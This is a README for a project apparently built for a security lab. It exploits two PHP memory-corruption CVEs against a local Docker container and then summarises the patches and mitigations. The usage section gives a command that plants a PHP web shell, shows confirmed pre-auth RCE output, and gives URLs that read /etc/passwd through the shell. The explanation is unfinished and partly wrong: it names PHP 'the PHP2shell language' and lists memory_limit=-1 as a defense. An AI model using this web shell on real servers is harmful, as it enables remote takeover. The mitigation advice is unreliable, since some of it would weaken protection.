# php2shell

Requires `python3`.

## Usage

```bash
docker compose up --build -d

python3 php2shell/tools/php2shell_auto.py -u http://127.0.0.1:8080 \
  -c "printf '<?php system(\$_GET[\"c\"]); ?>' > /var/www/html/shell.php; id"
```

This prints a php file to `/shell.php` that receives a command via the `c` query param and executes it in a shell!

Once the exploit command prints:

```text
╭─ RESULT ─────────────────────────────────────────────────────────╮
│ PRE-AUTH RCE CONFIRMED                                           │
│ uid=33(www-data) gid=33(www-data) groups=33(www-data)            │
╰──────────────────────────────────────────────────────────────────╯
```

You can visit any of these and see the output of the command in the HTML:

<http://127.0.0.1:8080/shell.php?c=id>
<http://127.0.0.1:8080/shell.php?c=whoami>
<http://127.0.0.1:8080/shell.php?c=cat+/etc/passwd>

You can also replace any of those commands with your own command. If it's in the Docker container and it exits, you'll see what it printed to `stdout`.


# Explanation TODO
A README describing the project setup, security problem, attack, defense, and major findings;





Setup: Using a docker to host a program with a creation/update date of April 2026, a python script is run to inject \_\_\_\_ to create a heap error.

\* Memory 12M





Security Problem: In previous versions of the PHP2shell language, two major errors were found that create memory-corruption. These being CVE-2026-109618 and CVE-2026-109619.

\* CVE-2026-109618 (out-of-memory cleanup): If the program hits an out-of-memory error, the interrupted data can be treated as valid and inserted into the program as if it was.

\* CVE-2026-109619 (stale global state): Even if the memory is freed, a request and the internal state tied to it is not always removed unless during a normal reset. This means a later request using the same worker can reuse the leftover state.

These two vulnerabilities mean anyone can run arbitrary or malicious code remotely on any web servers that have not been protected against it.





Attack:





Defense: There was a patch rolled out for the language on October 21st, 2026. This includes fixes for the two found vulnerabilities. The following information was found via the official [PHP webpage](https://www.php.net/archive/2026.php#2026-10-21-5) and github ([CVE-2026-109618](https://github.com/php/php-src/security/advisories/GHSA-w8hw-w9fx-j79w), [CVE-2026-109619](https://github.com/php/php-src/security/advisories/GHSA-6wmf-4rv5-p3rp)).

\* CVE-2026-109618 (out-of-memory cleanup): To avoid unsafe, early out of context exits, the variable longjmp() was removed and instead replaced with a “...graceful soft OOM triggered at the next VM safe point, and an immediate hard OOM using \_exit() if memory consumption reaches a second, higher threshold.” This patch means that during the shutdown procedure during an out-of-memory event, there will no longer be an invalid event and “PHP's normal ability to limit memory consumption is retained.” 



Another defense that was suggested included: 

&#x20;  \* Enforcing an administration level memory\_limit=-1

&#x20;  \* Keeping post\_max\_size conservative

&#x20;  \* Independently enforcing the decoded request size through the frontend

&#x20;  \* Reducing max\_input\_nesting\_level

&#x20;  \* Binding the number of inputs (including input variables, multipart parts, and headers within those parts and uploads). 

This would all mitigate any issues regarding out-of-memory loopholes and shutdowns, although it has been noted that this is not a full-proof solution, merely a weak defense.

&#x20;  \* CVE-2026-109619 (stale global state): Because the error lies within the session lifecycle, the proposed defenses stem back to interrupting or breaking the links within it. This included:

&#x20;  \* Removing fatal errors on any reachable or accessible paths to an attacker.

&#x20;  \* Removing warnings and diagnostics received after the normal request error state is cleared and all INI configuration that is applied before initializing requests.

&#x20;  \* Limiting the number of execution requests per worker.

These defenses aim to remove any idle or lingering information that could be changed to include malicious information or bits of code that may have been inserted into the heap to take advantage of the use-after-free, memory disclosure, or web worker’s privileges.





Major Findings: Out-of-memory errors and heap injection are very easy ways to corrupt data, insert malicious code, or even just access private information. Vulnerabilities such as these can also stay hidden or quiet for a long time. It is easy to overlook and not always the first thing an attacker will try, even if it is relatively simple, solely because many programs and webpages have protections against them. They are also relatively easy to defend against using conservative memory allocation, protection against hidden memory objects or files, and proper clearing or cleaning of information during and after a session.

